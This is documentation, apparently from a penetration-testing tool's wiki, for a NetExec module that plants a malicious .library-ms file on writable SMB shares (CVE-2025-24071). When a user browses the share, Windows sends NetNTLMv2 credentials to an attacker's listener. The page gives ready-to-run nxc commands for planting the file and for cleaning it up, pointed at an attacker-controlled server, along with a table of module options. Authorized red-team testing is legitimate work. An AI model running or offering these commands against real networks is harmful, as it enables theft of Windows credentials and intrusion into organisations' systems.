# Drop `.library-ms` for NTLM Coercion

The `drop-library-ms` module drops a malicious `.library-ms` onto writable SMB shares (CVE-2025-24071 / related Library-MS NTLM bugs). When a user browses the share, Windows contacts your listener and you capture NetNTLMv2.

***

#### Usage

### Plant the file

```bash
nxc smb <ip> -u user -p 'PASSWORD' -M drop-library-ms -o SERVER=<attacker-ip> NAME=test
```

### Clean up

```bash
nxc smb <ip> -u user -p 'PASSWORD' -M drop-library-ms -o SERVER=<attacker-ip> NAME=test CLEANUP=True
```

### Module options

| Option | Description | Required |
| --- | --- | --- |
| `SERVER` | Attacker / Responder / relay listener IP or hostname | Yes (unless cleanup-only workflows) |
| `NAME` | Base name of the `.library-ms` file | Yes |
| `IGNORE` | Comma-separated shares to skip (default: `C$,ADMIN$,NETLOGON,SYSVOL`) | No |
| `CLEANUP` | Delete previously dropped files (`True`/`False`) | No |

#### References

{% embed url="https://x.com/al3x_n3ff/status/1990436517823566313" %}
